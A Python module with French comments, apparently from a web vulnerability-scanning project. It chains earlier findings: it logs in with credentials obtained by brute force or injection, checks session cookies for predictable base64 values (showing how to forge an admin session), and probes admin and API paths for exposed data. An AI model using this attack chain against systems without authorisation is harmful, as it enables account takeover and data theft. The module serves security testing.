"""
Enchaînement d'attaques (post-exploitation) — la partie la plus valorisée
du projet avec le score de risque.

Idée : une faille seule, c'est une chose ; une faille qui en débloque une
autre, c'est un vrai scénario d'attaque. Ce module s'exécute en DERNIER et
réutilise ce que les modules précédents ont déposé dans le contexte :

  brute_force / injection_scanner  ->  identifiants ou cookies valides
                                       (context.credentials)
                                       ->  ON SE CONNECTE
                                       ->  on explore la zone protégée
                                       ->  on re-teste les pages accessibles
                                           UNE FOIS AUTHENTIFIÉ (nouvelles
                                           surfaces : IDOR, accès admin...)

On vérifie aussi, maintenant qu'on a une vraie session, les faiblesses de
gestion de session (cookie prédictible, pas de régénération après login).

C'est un exemple concret de « kill chain » : reconnaissance -> accès initial
-> mouvement latéral / élévation de privilèges.
"""

import base64
import re

from core.context import get_context, parse_page
from core.http import HttpClient
from core.module_base import AttackModule
from core.taxonomy import vuln, info
from core.webtest import short

ADMIN_PATHS = ["/admin", "/dashboard", "/administrator", "/users", "/api/users",
               "/api/admin/stats", "/settings", "/config", "/orders?id=1001"]


class AuthChain(AttackModule):
    name = "auth_chain"
    description = "Enchaînement : se connecte avec les identifiants trouvés et attaque la zone protégée (post-exploitation)"
    order = 70
    category = "Enchaînement"

    def run(self, target, options):
        ctx = get_context(options, target)
        creds = ctx.credentials
        if not creds:
            return [info("Enchaînement : aucun identifiant disponible",
                         "Aucun module amont n'a trouvé d'identifiants ni de session valides. "
                         "Lancer brute_force et/ou injection_scanner d'abord pour activer la chaîne.")]
        client = HttpClient(timeout=float(options.get("timeout", 6)))
        findings = [info(f"Enchaînement activé : {len(creds)} accès récupéré(s) en amont",
                         "Réutilisation des identifiants/sessions trouvés par les modules précédents.",
                         "\n".join(f"- {c['username']} @ {short(c['url']) or c['url']} "
                                   f"({'cookies' if c['cookies'] else c['password']})" for c in creds))]

        bases = ctx.get_web_bases(options, client)
        tested = set()
        for cred in creds:
            session = self._authenticate(client, cred)
            if session is None:
                continue
            findings += self._session_weaknesses(cred, session)
            for base in bases:
                if (cred["username"], base) in tested:
                    continue
                tested.add((cred["username"], base))
                findings += self._explore_protected(ctx, session, base, cred)
        return findings

    def _authenticate(self, client, cred):
        """Rejoue le login : soit on a déjà les cookies, soit on reposte."""
        session = client.clone()
        if cred.get("cookies"):
            session.cookies.update(cred["cookies"])
            return session
        if not cred["url"] or cred["password"].startswith("("):
            return session if cred.get("cookies") else None
        page = session.get(cred["url"])
        data = {}
        forms = parse_page(page.text).forms
        if forms:
            for i in forms[0]["inputs"]:
                data[i["name"]] = i["value"]
            ufield = next((i["name"] for i in forms[0]["inputs"]
                           if i["type"] in ("text", "email")), "username")
            pfield = next((i["name"] for i in forms[0]["inputs"] if i["type"] == "password"), "password")
            data[ufield] = cred["username"]
            data[pfield] = cred["password"]
        else:
            data = {"username": cred["username"], "password": cred["password"]}
        session.post(cred["url"], data=data, follow_redirects=False)
        return session if session.cookies else None

    def _session_weaknesses(self, cred, session):
        out = []
        for name, val in session.cookies.items():
            if "sess" not in name.lower() and name.lower() not in ("sid", "auth", "token"):
                continue
            try:
                decoded = base64.b64decode(val + "=" * (-len(val) % 4)).decode()
                if decoded and re.fullmatch(r"[\w.@-]+", decoded):
                    out.append(vuln("predictable_session",
                                    f"Session prédictible confirmée après connexion (« {name} »)",
                                    description=f"Une fois connecté en tant que « {cred['username']} », le cookie de "
                                                f"session vaut base64(« {decoded} »). On peut forger la session de "
                                                "n'importe quel utilisateur (ex. admin) sans mot de passe.",
                                    evidence=f"{name} = {val}  ->  {decoded!r}\n"
                                             f"Forger la session admin : base64('admin') = "
                                             f"{base64.b64encode(b'admin').decode()}", url=cred["url"]))
            except Exception:
                pass
        return out

    def _protected_candidates(self, ctx, base):
        """Liste de candidats = chemins courants + ce que la reconnaissance a trouvé."""
        paths = list(ADMIN_PATHS)
        for url in (ctx.data.get("protected_paths", []) + ctx.data.get("found_paths", [])):
            if url.startswith(base):
                p = url[len(base):] or "/"
                if p not in paths:
                    paths.append(p)
        idor = ctx.data.get("idor_endpoint", "")
        if idor.startswith(base):
            paths.append(idor[len(base):].replace("{}", "1"))
        return paths

    def _explore_protected(self, ctx, session, base, cred):
        out, reachable = [], []
        for path in self._protected_candidates(ctx, base):
            r = session.get(base + path)
            anon = HttpClient(timeout=4).get(base + path)
            if r.status == 200 and anon.status in (301, 302, 401, 403):
                reachable.append((path, r))
                body = re.sub(r"<[^>]+>", " ", r.text)
                body = re.sub(r"\s+", " ", body).strip()
                if re.search(r"admin|role|password|email|secret_flag|revenue|supprim|delete", body, re.I) \
                        and path not in ("/dashboard",):
                    sev_vuln = vuln("idor" if "api" in path or "user" in path else "missing_auth",
                                    f"Donnée sensible accessible après connexion : {path}",
                                    description=f"Authentifié comme « {cred['username']} », on accède à {path} qui "
                                                "expose des données normalement réservées : l'enchaînement "
                                                "login -> navigation protégée réussit.",
                                    evidence=f"{path} -> 200 (anonyme : {anon.status})\n{body[:250]}",
                                    url=base + path)
                    out.append(sev_vuln)
        if reachable:
            out.append(info(f"Zone protégée explorée en tant que « {cred['username']} »",
                            f"{len(reachable)} page(s) protégée(s) atteinte(s) après authentification.",
                            "\n".join(f"{p} -> {r.status}" for p, r in reachable)))
        return out
